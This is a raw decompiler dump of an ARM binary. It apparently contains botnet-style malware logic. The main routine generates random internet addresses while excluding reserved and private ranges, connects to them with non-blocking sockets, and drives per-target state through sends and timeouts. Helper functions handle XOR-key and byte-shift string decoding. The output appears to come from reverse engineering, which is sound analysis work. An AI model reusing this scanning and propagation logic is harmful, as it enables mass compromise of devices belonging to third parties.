    *(int *)(iVar20 + (int)DAT_00014e78) = iVar20 * 4 + DAT_00014e74;
    iVar20 = iVar20 + 4;
  } while (iVar20 != 0x18);
  *DAT_00014e70 = 0;
  *DAT_00014e80 = DAT_00014e7c;
  iVar20 = 4;
  do {
    iVar7 = iVar20;
    *(int *)(iVar7 + (int)DAT_00014e80) = iVar7 * 4 + DAT_00014e7c;
    iVar20 = iVar7 + 4;
  } while (iVar7 + 4 != 0x18);
  *DAT_00014e70 = 6;
  FUN_0002c8a0(DAT_00014e74,0,iVar7 + 0x4c);
  FUN_0002c8a0(DAT_00014e7c,0,0x60);
  iVar20 = FUN_00020bec(DAT_00014e78,DAT_00014e80);
  piVar11 = DAT_00014e88;
  *DAT_00014e84 = iVar20;
  *piVar11 = 1;
  FUN_0000fd10(DAT_00014e8c);
  local_530[0] = auStack_518;
  local_520 = 0;
LAB_00013f84:
  do {
    *(undefined4 *)((int)auStack_538 + iVar17) = DAT_00014e90;
    iVar7 = FUN_0000f71c(DAT_00014e94,DAT_00014e98,0x708,1);
    piVar11 = DAT_00014e78;
    iVar20 = DAT_00014e74;
    if (iVar7 == 1) {
      *DAT_00014e70 = 0;
      *piVar11 = iVar20;
      iVar20 = 4;
      do {
        *(int *)(iVar20 + (int)DAT_00014e78) = iVar20 * 4 + DAT_00014e74;
        piVar11 = DAT_00014e80;
        iVar20 = iVar20 + 4;
      } while (iVar20 != 0x18);
      *DAT_00014e70 = 0;
      *piVar11 = DAT_00014e7c;
      iVar20 = 4;
      do {
        iVar7 = iVar20;
        *(int *)(iVar7 + (int)DAT_00014e80) = iVar7 * 4 + DAT_00014e7c;
        iVar20 = iVar7 + 4;
      } while (iVar7 + 4 != 0x18);
      *DAT_00014e70 = 6;
      piVar11 = DAT_00014e78;
      FUN_0002c8a0(DAT_00014e74,0,iVar7 + 0x4c);
      FUN_0002c8a0(DAT_00014e7c,0,0x60);
      iVar20 = FUN_00020bec(piVar11,DAT_00014e80);
      piVar5 = DAT_00014e88;
      *DAT_00014e84 = iVar20;
      *piVar5 = 1;
      iVar20 = FUN_0000fd10(DAT_00014e8c);
      if (iVar20 == 0) {
        FUN_0002cb54(DAT_00014e8c,*piVar11);
        iVar20 = FUN_0000fe4c(DAT_00014e8c);
      }
      else {
        iVar20 = FUN_0000fe4c(DAT_00014e8c);
      }
      if (((iVar20 == 1) && (iVar20 = FUN_000114a4(DAT_00014f0c), iVar20 != 0)) &&
         (iVar7 = FUN_00015924(), iVar7 != 0)) {
        FUN_0002cb54(DAT_00014e8c,iVar20);
      }
      *(undefined1 **)((int)auStack_538 + iVar17) = auStack_3c;
      puVar12 = (uint *)FUN_0000f998(DAT_00014e90,0x271,DAT_00014ee8,DAT_00014ee4);
      iVar20 = FUN_00030f88();
      if ((iVar20 % 2 == 1) || (puVar12 == (uint *)0x0)) {
        FUN_0002c8a0(local_530[0],0,0x400);
        FUN_0000f5bc(local_530[0],1);
        puVar12 = local_530[0];
      }
      do {
        puVar13 = (undefined1 *)FUN_0002ca64(puVar12,0x2c);
        if (puVar13 != (undefined1 *)0x0) {
          *puVar13 = 0;
        }
        iVar20 = FUN_0002d138(puVar12,DAT_00014eec);
        if (iVar20 != 0) {
          local_64 = 0;
          local_60 = 0;
          local_5c = 0;
          local_58 = 0;
          uVar18 = FUN_0002c960();
          if ((6 < uVar18) && (uVar18 < 0x11)) {
            FUN_0002cb54(&local_64,iVar20);
            iVar20 = DAT_00014f04;
            *DAT_00014e70 = 0;
            iVar15 = 0;
            iVar7 = 1;
            do {
              iVar16 = FUN_0002ce60(iVar20,&local_64);
              if (iVar16 != 0) break;
              piVar11 = (int *)(iVar15 + DAT_00014f00);
              iVar15 = iVar15 + 4;
              if (1 < *piVar11 - 1U) {
                FUN_0002c8a0(iVar20,0,0x22);
                FUN_0002ca3c(*DAT_00014e70 * 0x22 + DAT_00014f04,&local_64);
                iVar7 = *DAT_00014e70 * 0x22 + DAT_00014f04;
                iVar20 = FUN_0002c960(iVar7);
                thunk_FUN_00036770(iVar7 + iVar20,DAT_00014eec,2);
                iVar7 = *DAT_00014e70 * 0x22 + DAT_00014f04;
                iVar20 = FUN_0002c960(iVar7);
                thunk_FUN_00036770(iVar7 + iVar20,DAT_00014f08,5);
                *(undefined4 *)(DAT_00014f00 + *DAT_00014e70 * 4) = 1;
                break;
              }
              *DAT_00014e70 = iVar7;
              iVar7 = iVar7 + 1;
              iVar20 = iVar20 + 0x22;
            } while (iVar7 != 0x2e);
          }
        }
        puVar12 = (uint *)FUN_0002d138(0,DAT_00014ef0);
      } while (puVar12 != (uint *)0x0);
      *(undefined1 **)((int)auStack_538 + iVar17) = auStack_3c;
      iVar20 = FUN_0000f998(DAT_00014e90,0x271,DAT_00014ef4,DAT_00014ef8);
      if (iVar20 != 0) {
        iVar7 = FUN_00027bb4();
        if ((iVar7 == 1) && (iVar20 = FUN_0000f92c(iVar20,1,DAT_00014f10,1), iVar20 != 0)) {
          *DAT_00014e9c = 1;
        }
        else {
          *DAT_00014e9c = 0;
        }
      }
      iVar20 = FUN_0000ff48(DAT_00014ea4,*DAT_00014ea0,DAT_00014efc,DAT_00014e8c);
      piVar11 = DAT_00014e70;
      if (iVar20 == 0) {
        *DAT_00014ea8 = 0;
        *piVar11 = 0;
        iVar20 = 0;
        do {
          if (local_520 == 0x2c) {
            local_520 = 0;
            iVar7 = DAT_00014f04;
          }
          else {
            local_520 = local_520 + 1;
            iVar7 = local_520 * 0x22 + DAT_00014f04;
          }
          FUN_0002c8a0(auStack_96,0,0x22);
          uVar14 = FUN_0002c960(iVar7);
          thunk_FUN_00036770(auStack_96,iVar7,uVar14);
          iVar7 = FUN_0002d138(auStack_96,DAT_00014eec);
          if (iVar7 != 0) {
            iVar15 = FUN_00015924();
            if (iVar15 == 0) {
              *(undefined4 *)(DAT_00014f00 + local_520 * 4) = 0;
            }
            else {
              uVar14 = FUN_0002d138(0,DAT_00014eec);
              iVar20 = iVar20 + 1;
              if (*(uint *)(DAT_00014f00 + local_520 * 4) < 4) {
                iVar15 = FUN_0000f56c();
                if (iVar15 == 0) {
                  uVar14 = 0x1b59;
                }
                else {
                  uVar14 = FUN_000315ac(uVar14);
                }
                iVar16 = FUN_0000ff48(iVar7,uVar14,DAT_00014efc,DAT_00014e8c);
                iVar15 = DAT_00014f00;
                if (iVar16 != 0) {
                  *DAT_00014ea8 = 1;
                  uVar8 = DAT_00014ea4;
                  *(undefined4 *)(DAT_00014f00 + local_520 * 4) = 0xffffffff;
                  FUN_00027cc8(uVar8,iVar7);
                  *DAT_00014ea0 = uVar14;
                  break;
                }
                iVar7 = *(int *)(DAT_00014f00 + local_520 * 4);
                *DAT_00014ea8 = 0;
                *(int *)(iVar15 + local_520 * 4) = iVar7 + 1;
                if (9 < iVar20) break;
              }
            }
          }
          iVar7 = *DAT_00014e70;
          *DAT_00014e70 = iVar7 + 1;
        } while (iVar7 + 1 < 0x2d);
      }
      else {
        *DAT_00014ea8 = 1;
      }
    }
    if (*DAT_00014e9c != 0) goto LAB_00014884;
  } while (local_524 < 1);
  uVar18 = local_530[2][7];
  local_51c = 0;
  puVar12 = local_530[2];
  puVar21 = local_530[2];
joined_r0x00013fdc:
  if (uVar18 == 0) {
    uVar18 = FUN_00028b7c();
    puVar12[7] = uVar18;
  }
  puVar6 = local_530[1];
  switch((char)puVar12[3]) {
  case '\0':
    if (*(char *)((int)puVar12 + 0xd) == '\x01') {
      uVar18 = puVar12[9];
      *puVar21 = 0;
      puVar21[1] = 0;
      puVar21[2] = 0;
      puVar21[3] = 0;
      puVar21[4] = 0;
      puVar21[5] = 0;
      puVar21[6] = 0;
      piVar11 = DAT_00014ecc;
      puVar21[7] = 0;
      iVar20 = *piVar11;
      puVar21[8] = 0;
      puVar21[9] = 0;
      puVar12[9] = uVar18;
      if ((iVar20 - 1U < 2) && (iVar20 == 1)) {
        iVar20 = FUN_00030f88();
        *DAT_00014ed4 =
             (char)iVar20 +
             ((char)((int)((ulonglong)((longlong)DAT_00014ed0 * (longlong)iVar20) >> 0x20) + iVar20
                    >> 7) - (char)(iVar20 >> 0x1f)) * '!';
        iVar7 = FUN_00030f88();
        iVar20 = DAT_00014ed8;
        DAT_00014ed4[1] =
             (char)iVar7 +
             ((char)((int)((ulonglong)((longlong)DAT_00014ed8 * (longlong)iVar7) >> 0x20) + iVar7 >>
                    7) - (char)(iVar7 >> 0x1f));
        iVar7 = FUN_00030f88();
        DAT_00014ed4[2] =
             (char)iVar7 +
             ((char)((int)((ulonglong)((longlong)iVar20 * (longlong)iVar7) >> 0x20) + iVar7 >> 7) -
             (char)(iVar7 >> 0x1f));
        iVar7 = FUN_00030f88();
        DAT_00014ed4[3] =
             (char)iVar7 +
             ((char)((int)((ulonglong)((longlong)iVar20 * (longlong)iVar7) >> 0x20) + iVar7 >> 7) -
             (char)(iVar7 >> 0x1f));
        do {
          bVar1 = *DAT_00014ed4;
          if (bVar1 != 10 && bVar1 != 0) {
            if (bVar1 == 100) {
              if (0x3f < DAT_00014ed4[1] - 0x40) goto LAB_00014658;
            }
            else if (bVar1 != 0x7f) {
              if (bVar1 == 0xa9) {
                if (DAT_00014ed4[1] != 0xfe) goto LAB_00014658;
              }
              else if (bVar1 == 0xac) {
                if (0x10 < DAT_00014ed4[1]) goto LAB_00014658;
              }
              else if (bVar1 == 0xc0) {
                bVar2 = DAT_00014ed4[1];
                if (bVar2 == 0) {
                  if (DAT_00014ed4[2] != 2) goto LAB_00014658;
                }
                else if (bVar2 == 0x58) {
                  if (DAT_00014ed4[2] != 99) goto LAB_00014658;
                }
                else if (bVar2 != 0xa8) goto LAB_000146f0;
              }
              else if (bVar1 == 0xc6) {
                if ((1 < DAT_00014ed4[1] - 0x12) &&
                   ((DAT_00014ed4[1] != 0x33 || (DAT_00014ed4[2] != 100)))) goto LAB_00014658;
              }
              else {
LAB_000146f0:
                if (bVar1 == 0xcb) {
                  if ((DAT_00014ed4[1] != 0) || (DAT_00014ed4[2] != 0x71)) goto LAB_00014658;
                }
                else if (bVar1 < 0xe0) goto LAB_00014658;
              }
            }
          }
          iVar20 = FUN_00030f88();
          *DAT_00014ed4 =
               (char)iVar20 +
               ((char)((int)((ulonglong)((longlong)DAT_00014ed0 * (longlong)iVar20) >> 0x20) +
                       iVar20 >> 7) - (char)(iVar20 >> 0x1f)) * '!';
          iVar7 = FUN_00030f88();
          iVar20 = DAT_00014ed8;
          DAT_00014ed4[1] =
               (char)iVar7 +
               ((char)((int)((ulonglong)((longlong)DAT_00014ed8 * (longlong)iVar7) >> 0x20) + iVar7
                      >> 7) - (char)(iVar7 >> 0x1f));
          iVar7 = FUN_00030f88();
          lVar4 = (longlong)iVar20 * (longlong)iVar7;
          iVar7 = iVar7 + (((int)((ulonglong)lVar4 >> 0x20) + iVar7 >> 7) - (iVar7 >> 0x1f));
          DAT_00014ed4[2] = (byte)iVar7;
          iVar7 = FUN_00030f88(iVar7,(int)lVar4);
          DAT_00014ed4[3] =
               (char)iVar7 +
               ((char)((int)((ulonglong)((longlong)iVar20 * (longlong)iVar7) >> 0x20) + iVar7 >> 7)
               - (char)(iVar7 >> 0x1f));
        } while( true );
      }
      uVar18 = FUN_00013ab0();
      puVar12[2] = uVar18;
    }
    goto LAB_000142a8;
  case '\x01':
    local_118[0] = 0;
    iVar20 = 4;
    do {
      iVar7 = iVar20;
      *(undefined4 *)((int)local_118 + iVar7) = 0;
      iVar20 = iVar7 + 4;
    } while (iVar7 + 4 != 0x80);
    uVar18 = *puVar12;
    local_118[uVar18 >> 5] = local_118[uVar18 >> 5] | iVar7 + -0x7b << (uVar18 & 0x1f);
    local_40 = local_530[1];
    local_44 = 0;
    *(undefined4 **)((int)auStack_538 + iVar17) = &local_44;
    iVar20 = FUN_00028988(uVar18 + iVar7 + -0x7b,0,local_118,0);
    if (iVar20 != 1) {
      if ((iVar20 == -1) || (uVar19 = puVar12[7], uVar18 = FUN_00028b7c(0), uVar19 + 6 < uVar18))
      goto LAB_00014270;
      break;
    }
    uVar18 = FUN_00028b7c(0);
    uVar19 = *puVar12;
    puVar12[7] = uVar18;
    local_38 = 0;
    local_34[0] = 4;
    *(undefined4 **)((int)auStack_538 + iVar17) = local_34;
    FUN_0002f1dc(uVar19,1,4,&local_38);
    if (local_38 != 0) {
LAB_00014270:
      FUN_00013d70(puVar21);
      goto LAB_00014278;
    }
    uVar19 = *puVar12;
    uVar18 = FUN_000283a0(uVar19,3);
    FUN_000283a0(uVar19,4,uVar18 & 0xfffff7ff);
    FUN_00013d34(puVar21,2);
    local_51c = local_51c + 1;
    if (local_51c != local_524) goto LAB_0001413c;
    goto LAB_00013f84;
  case '\x02':
    local_58 = 0;
    local_64 = 0;
    local_60 = 0;
    local_5c = 0;
    uVar14 = *DAT_00014ea0;
    FUN_0002cb54(&local_64,DAT_00014ea4);
    iVar20 = FUN_0000fe4c(DAT_00014e8c);
    if ((iVar20 == 0) && (*DAT_00014ea8 == 0)) {
      FUN_0002cb54(&local_64,DAT_00014e8c);
      uVar14 = *DAT_00014ec8;
    }
    uVar8 = FUN_0002e910(puVar12[2]);
    iVar20 = FUN_0000fe4c();
    if (((iVar20 == 1) && (iVar20 = FUN_00030f88(), iVar20 % 2 == 1)) &&
       (iVar20 = *DAT_00014e84, *DAT_00014e70 = 0, 0 < iVar20)) {
      do {
        uVar18 = FUN_00010168(uVar8);
        uVar19 = FUN_00010168(DAT_00014e80[*DAT_00014e70]);
        uVar9 = FUN_00010168(DAT_00014e78[*DAT_00014e70]);
        uVar10 = FUN_00010168(DAT_00014e80[*DAT_00014e70]);
        if ((uVar19 & uVar18) == (uVar10 & uVar9)) {
          FUN_0002cc88(&local_64,DAT_00014e78[*DAT_00014e70],0x10);
          uVar14 = *DAT_00014ec8;
          break;
        }
        iVar7 = *DAT_00014e70;
        iVar20 = *DAT_00014e84;
        *DAT_00014e70 = iVar7 + 1;
      } while (iVar7 + 1 < iVar20);
    }
    FUN_0002c8a0(local_530[0],0,0x400);
    iVar20 = FUN_00013470(puVar12[5],DAT_00014eac);
    if (iVar20 < 2) {
      FUN_00029a24(local_530[0],puVar12[5],&local_64,uVar14);
    }
    else {
      local_68 = 0;
      local_74 = 0;
      local_70 = 0;
      local_6c = 0;
      FUN_00013500(puVar12[2],&local_74);
      iVar20 = FUN_000133e8(puVar12[5],DAT_00014eb0);
      iVar7 = FUN_000133e8(puVar12[5],DAT_00014eb4);
      puVar6 = local_530[0];
      if (iVar7 < iVar20) {
        uVar18 = puVar12[5];
        *(undefined4 **)((int)auStack_538 + iVar17) = &local_74;
        FUN_00029a24(puVar6,uVar18,&local_64,uVar14);
      }
      else {
        uVar18 = puVar12[5];
        *(undefined4 *)((int)auStack_538 + iVar17) = uVar14;
        FUN_00029a24(puVar6,uVar18,&local_74,&local_64);
      }
    }
    uVar14 = FUN_0002c960(local_530[0]);
    iVar20 = FUN_0002f42c(*puVar12,local_530[0],uVar14,0x4000);
    if (iVar20 < 0) goto LAB_00014270;
    *(undefined1 *)((int)puVar12 + 0xd) = 2;
    FUN_00013d34(puVar21,3);
    break;
  case '\x03':
    uVar18 = *puVar12;
    uVar19 = puVar12[9];
    *(undefined4 *)((int)auStack_538 + iVar17) = DAT_00014eb8;
    iVar20 = FUN_00013cd8(uVar18,puVar6,uVar19,0x400);
    if ((iVar20 != 0) && (iVar20 = FUN_0002d080(puVar12[9],DAT_00014ebc), iVar20 != 0)) {
      uVar18 = FUN_00028b7c(0);
      puVar12[7] = uVar18;
      *(undefined1 *)((int)puVar12 + 0xd) = 1;
      FUN_00013d34(puVar21,0);
      local_51c = local_51c + 1;
      if (local_51c != local_524) goto LAB_0001413c;
      goto LAB_00013f84;
    }
    uVar19 = puVar12[7];
    uVar18 = FUN_00028b7c(0);
    if (uVar19 + 10 < uVar18) goto LAB_00014270;
    local_51c = local_51c + 1;
    if (local_51c == local_524) goto LAB_00013f84;
    goto LAB_0001413c;
  }
  goto switchD_00013fe8_default;
LAB_00014884:
  FUN_000326a8(5);
  goto LAB_00013f84;
LAB_00014658:
  iVar20 = FUN_00030f88();
  if ((iVar20 + ((int)((longlong)DAT_00014edc * (longlong)iVar20 >> 0x26) - (iVar20 >> 0x1f)) * -200
       == 1) && (*DAT_00014e88 == 1)) {
    uVar18 = FUN_00020a58(DAT_00014e78,DAT_00014e80,*DAT_00014e84,auStack_3c);
    puVar12[2] = uVar18 >> 0x18 | (uVar18 & 0xff0000) >> 8 | (uVar18 & 0xff00) << 8 | uVar18 << 0x18
    ;
  }
  else {
    bVar1 = DAT_00014ed4[3];
    bVar2 = *DAT_00014ed4;
    bVar3 = DAT_00014ed4[1];
    local_68 = 0;
    *(uint *)((int)auStack_538 + iVar17) = (uint)DAT_00014ed4[2];
    local_74 = 0;
    local_70 = 0;
    local_6c = 0;
    *(uint *)((int)auStack_538 + iVar17 + 4) = (uint)bVar1;
    FUN_00013a78(&local_74,DAT_00014ee0,bVar2,bVar3);
    uVar18 = FUN_0002e92c(&local_74);
    puVar12[2] = uVar18;
  }
LAB_000142a8:
  local_54 = 2;
  local_4c = 0;
  local_48 = 0;
  iVar20 = FUN_00030f88();
  iVar20 = (iVar20 + (((int)((ulonglong)((longlong)DAT_00014ec0 * (longlong)iVar20) >> 0x20) +
                       iVar20 >> 3) - (iVar20 >> 0x1f)) * -0xe) * 0x814;
  iVar7 = *(int *)(iVar20 + DAT_00014ec4 + 8);
  local_50 = puVar12[2];
  local_52 = (ushort)((uint)(iVar7 << 0x10) >> 8) | (ushort)(byte)((uint)iVar7 >> 8);
  puVar12[5] = iVar20 + DAT_00014ec4 + 0x14;
  uVar18 = FUN_0002f5b8(2,1,0);
  *puVar12 = uVar18;
  if (uVar18 == 0xffffffff) {
switchD_00013fe8_default:
    local_51c = local_51c + 1;
    if (local_51c == local_524) goto LAB_00013f84;
  }
  else {
    uVar19 = FUN_000283a0(uVar18,3,0);
    FUN_000283a0(uVar18,4,uVar19 | 0x800);
    iVar20 = FUN_0002f0e0(*puVar12,&local_54,0x10);
    if ((iVar20 == -1) && (piVar11 = (int *)FUN_0002933c(), *piVar11 != 0x73)) {
      FUN_00013d70(puVar21);
LAB_00014278:
      local_51c = local_51c + 1;
      if (local_51c == local_524) goto LAB_00013f84;
    }
    else {
      FUN_00013d34(puVar21,1);
      local_51c = local_51c + 1;
      if (local_51c == local_524) goto LAB_00013f84;
    }
  }
LAB_0001413c:
  puVar21 = puVar21 + 10;
  uVar18 = puVar12[0x11];
  puVar12 = puVar12 + 10;
  goto joined_r0x00013fdc;
}

// ---------------------------------------------------------
// Function: FUN_00014f94 @ 00014f94
// ---------------------------------------------------------

void FUN_00014f94(uint param_1,int param_2,int param_3)

{
  uint uVar1;
  int iVar2;
  char cVar3;
  bool bVar4;
  
  param_1 = param_1 & 0xffff;
  if (param_3 != 0) {
    iVar2 = 0;
    do {
      cVar3 = '\b';
      param_1 = param_1 ^ (uint)*(byte *)(iVar2 + param_2) << 8;
      do {
        bVar4 = (param_1 & 0x8000) != 0;
        uVar1 = param_1 << 0x11;
        if (bVar4) {
          param_1 = (param_1 << 1 ^ 0xffff8005) & 0xffff;
        }
        cVar3 = cVar3 + -1;
        if (!bVar4) {
          param_1 = uVar1 >> 0x10;
        }
      } while (cVar3 != '\0');
      iVar2 = iVar2 + 1;
    } while (iVar2 != param_3);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00014ff8 @ 00014ff8
// ---------------------------------------------------------

undefined4 FUN_00014ff8(int param_1,uint param_2,uint *param_3,undefined1 param_4)

{
  undefined4 uVar1;
  uint uVar2;
  
  uVar2 = *param_3;
  if (uVar2 < param_2) {
    *(undefined1 *)(uVar2 + param_1) = param_4;
    uVar1 = 0;
    *param_3 = uVar2 + 1;
  }
  else {
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---------------------------------------------------------
// Function: FUN_0001501c @ 0001501c
// ---------------------------------------------------------

undefined4 FUN_0001501c(undefined4 param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  char local_22 [10];
  
  if (param_4 < 0) {
    iVar3 = FUN_00014ff8();
    if (iVar3 < 0) {
      return 0xffffffff;
    }
    param_4 = -param_4;
    uVar1 = 0;
  }
  else {
    if (param_4 == 0) {
      return 0;
    }
    uVar1 = 0;
  }
  do {
    iVar2 = (int)((longlong)DAT_000150fc * (longlong)param_4 >> 0x22) - (param_4 >> 0x1f);
    local_22[uVar1] = (char)param_4 + (char)iVar2 * -10 + '0';
    uVar1 = uVar1 + 1;
    iVar3 = iVar2;
    if (iVar2 != 0) {
      iVar3 = 1;
    }
    if (9 < uVar1) {
      iVar3 = 0;
    }
    param_4 = iVar2;
  } while (iVar3 != 0);
  if (uVar1 != 0) {
    pcVar4 = local_22 + uVar1;
    do {
      iVar3 = FUN_00014ff8(param_1,param_2,param_3,pcVar4[-1]);
      pcVar4 = pcVar4 + -1;
      if (iVar3 < 0) {
        return 0xffffffff;
      }
    } while (pcVar4 != local_22);
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_00015100 @ 00015100
// ---------------------------------------------------------

undefined4 FUN_00015100(undefined4 param_1,undefined4 param_2,undefined4 param_3,char *param_4)

{
  char cVar1;
  int iVar2;
  
  cVar1 = *param_4;
  while( true ) {
    if (cVar1 == '\0') {
      return 0;
    }
    iVar2 = FUN_00014ff8(param_1,param_2,param_3);
    if (iVar2 < 0) break;
    param_4 = param_4 + 1;
    cVar1 = *param_4;
  }
  return 0xffffffff;
}

// ---------------------------------------------------------
// Function: FUN_00015168 @ 00015168
// ---------------------------------------------------------

int FUN_00015168(int *param_1)

{
  int iVar1;
  
  iVar1 = param_1[1] - *param_1;
  if (iVar1 < 0) {
    iVar1 = iVar1 + 0x80;
  }
  return iVar1;
}

// ---------------------------------------------------------
// Function: FUN_0001517c @ 0001517c
// ---------------------------------------------------------

int FUN_0001517c(void)

{
  uint uVar1;
  int iVar2;
  
  uVar1 = FUN_00015168();
  iVar2 = 1 - uVar1;
  if (1 < uVar1) {
    iVar2 = 0;
  }
  return iVar2;
}

// ---------------------------------------------------------
// Function: FUN_0001519c @ 0001519c
// ---------------------------------------------------------

int FUN_0001519c(int *param_1)

{
  int iVar1;
  
  iVar1 = (*param_1 + -1) - param_1[1];
  if (iVar1 < 0) {
    iVar1 = iVar1 + 0x80;
  }
  return iVar1;
}

// ---------------------------------------------------------
// Function: FUN_000151b4 @ 000151b4
// ---------------------------------------------------------

undefined4 FUN_000151b4(void)

{
  return DAT_000151bc;
}

// ---------------------------------------------------------
// Function: FUN_000151c0 @ 000151c0
// ---------------------------------------------------------

undefined4 FUN_000151c0(void)

{
  return DAT_000151c8;
}

// ---------------------------------------------------------
// Function: FUN_000151cc @ 000151cc
// ---------------------------------------------------------

void FUN_000151cc(int param_1,int param_2)

{
  int iVar1;
  byte local_20 [20];
  
  thunk_FUN_00036770(local_20,DAT_0001523c,0x10);
  if (0 < param_2) {
    iVar1 = 0;
    do {
      *(byte *)(iVar1 + param_1) = *(byte *)(iVar1 + param_1) ^ local_20[iVar1 % 0x10];
      iVar1 = iVar1 + 1;
    } while (iVar1 != param_2);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00015240 @ 00015240
// ---------------------------------------------------------

void FUN_00015240(int param_1,int param_2)

{
  int iVar1;
  
  if (param_2 < 1) {
    return;
  }
  iVar1 = 0;
  do {
    *(char *)(iVar1 + param_1) = *(char *)(iVar1 + param_1) + -1;
    iVar1 = iVar1 + 1;
  } while (iVar1 != param_2);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00015268 @ 00015268
// ---------------------------------------------------------

void FUN_00015268(int param_1,int param_2,int param_3,undefined4 param_4)

{
  int extraout_r1;
  int iVar1;
  
  if (0 < param_2) {
    iVar1 = 0;
    do {
      FUN_000282dc(iVar1,param_4);
      *(byte *)(iVar1 + param_1) = *(byte *)(iVar1 + param_1) ^ *(byte *)(extraout_r1 + param_3);
      iVar1 = iVar1 + 1;
    } while (iVar1 != param_2);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000152b4 @ 000152b4
// ---------------------------------------------------------

undefined4 FUN_000152b4(void)

{
  return 1;
}

// ---------------------------------------------------------
// Function: FUN_000152bc @ 000152bc
// ---------------------------------------------------------

bool FUN_000152bc(void)

{
  bool bVar1;
  char local_4;
  char cStack_3;
  char cStack_2;
  char cStack_1;
  
  local_4 = (char)DAT_0001530c;
  if (((local_4 == 'x') && (cStack_3 = (char)((uint)DAT_0001530c >> 8), cStack_3 == 'V')) &&
     (cStack_2 = (char)((uint)DAT_0001530c >> 0x10), cStack_2 == '4')) {
    cStack_1 = (char)((uint)DAT_0001530c >> 0x18);
    bVar1 = cStack_1 == '\x12';
  }
  else {
    bVar1 = false;
  }
  return bVar1;
}

// ---------------------------------------------------------
// Function: FUN_00015310 @ 00015310
// ---------------------------------------------------------

uint FUN_00015310(uint param_1)

{
  uint uVar1;
  
  if (9 < (param_1 & 0xffff)) {
    if (((param_1 & 0xffff) - 10) * 0x10000 < 0x50001) {
      uVar1 = param_1 + 0x37 & 0xff;
    }
    else {
      uVar1 = 0xff;
    }
    return uVar1;
  }
  return param_1 + 0x30 & 0xff;
}

// ---------------------------------------------------------
// Function: FUN_00015344 @ 00015344
// ---------------------------------------------------------

undefined4 FUN_00015344(int *param_1,int param_2,undefined4 param_3,int *param_4)

{
  undefined4 uVar1;
  int extraout_r1;
  int iVar2;
  
  if (*param_1 == param_1[1]) {
    uVar1 = 0;
  }
  else {
    uVar1 = FUN_00030fa0(param_1[1]);
    FUN_000282dc(uVar1,param_1[1] - *param_1);
    iVar2 = (extraout_r1 + *param_1) % 0x80;
    if (param_2 != 0) {
      thunk_FUN_00036770(param_2,param_1 + iVar2 * 0x26 + 2,0x14);
    }
    thunk_FUN_00036770(param_3,param_1 + iVar2 * 0x26 + 7,param_1[(iVar2 + 1) * 0x26 + 1]);
    *param_4 = param_1[(iVar2 + 1) * 0x26 + 1];
    uVar1 = 1;
  }
  return uVar1;
}

// ---------------------------------------------------------
// Function: FUN_00015420 @ 00015420
// ---------------------------------------------------------

void FUN_00015420(int param_1,int param_2,int param_3)

{
  int iVar1;
  undefined1 auStack_b0 [128];
  undefined1 local_30 [20];
  undefined1 auStack_1c [8];
  
  iVar1 = FUN_00030fa0();
  if ((iVar1 + ((int)((longlong)DAT_000154e0 * (longlong)iVar1 >> 0x22) - (iVar1 >> 0x1f)) * -0x12
       == 1) && (iVar1 = FUN_00015168(DAT_000154e4), 8 < iVar1)) {
    iVar1 = FUN_00015344(DAT_000154e4,local_30,auStack_b0,auStack_1c);
    if (iVar1 == 1) {
      if (param_3 < 1) {
        return;
      }
      iVar1 = 0;
      do {
        *(undefined1 *)(iVar1 + param_1) = local_30[iVar1];
        iVar1 = iVar1 + 1;
      } while (iVar1 != param_3);
      return;
    }
  }
  if (0 < param_3) {
    iVar1 = 0;
    do {
      *(undefined1 *)(iVar1 + param_1) = *(undefined1 *)(iVar1 + param_2);
      iVar1 = iVar1 + 1;
    } while (iVar1 != param_3);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000154e8 @ 000154e8
// ---------------------------------------------------------

undefined4 FUN_000154e8(char *param_1,char *param_2,int param_3)

{
  undefined4 uVar1;
  
  if ((*param_1 == *param_2) && (param_1[1] == param_2[1])) {
    if (param_3 == 0) {
      uVar1 = 1;
    }
    else {
      thunk_FUN_00036770(param_3,param_1 + 2,2);
      uVar1 = 1;
    }
  }
  else {
    uVar1 = 0;
  }
  return uVar1;
}

// ---------------------------------------------------------
// Function: FUN_0001554c @ 0001554c
// ---------------------------------------------------------

void FUN_0001554c(undefined1 *param_1,undefined1 *param_2,undefined2 param_3)

{
  undefined2 local_a [3];
  
  *param_1 = *param_2;
  param_1[1] = param_2[1];
  local_a[0] = param_3;
  thunk_FUN_00036770(param_1 + 2,local_a,2);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00015588 @ 00015588
// ---------------------------------------------------------

void FUN_00015588(void)

{
  int iVar1;
  undefined1 uVar2;
  
  iVar1 = DAT_000155c8;
  thunk_FUN_00036770(DAT_000155c8,DAT_000155cc,9);
  uVar2 = FUN_00030fa0();
  *(undefined1 *)(iVar1 + 5) = uVar2;
  uVar2 = FUN_00030fa0();
  *(undefined1 *)(iVar1 + 6) = uVar2;
  uVar2 = FUN_00030fa0();
  *(undefined1 *)(iVar1 + 7) = uVar2;
  uVar2 = FUN_00030fa0();
  *(undefined1 *)(iVar1 + 8) = uVar2;
  return;
}

// ---------------------------------------------------------
// Function: FUN_000155d0 @ 000155d0
// ---------------------------------------------------------

void FUN_000155d0(int param_1)

{
  undefined1 uVar1;
  int iVar2;
  undefined1 uVar3;
  undefined2 uVar4;
  
  iVar2 = DAT_00015630;
  thunk_FUN_00036770(DAT_00015630,DAT_00015634,9);
  uVar3 = FUN_00030fa0();
  uVar1 = *DAT_00015638;
  *(undefined1 *)(iVar2 + 5) = uVar3;
  *(undefined1 *)(iVar2 + 6) = uVar1;
  uVar4 = FUN_00014f94(0,iVar2,7);
  if (param_1 == 1) {
    *(char *)(iVar2 + 8) = (char)uVar4;
  }
  *(char *)(iVar2 + 7) = (char)((ushort)uVar4 >> 8);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001563c @ 0001563c
// ---------------------------------------------------------

undefined4 FUN_0001563c(void)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  
  iVar2 = FUN_00028b7c(0);
  piVar1 = DAT_000156b0;
  iVar3 = *DAT_000156b0;
  if (iVar3 == 0) {
    iVar3 = (iVar2 - *DAT_000156b4) * 100;
    if (399 < iVar3) {
      iVar3 = 400;
    }
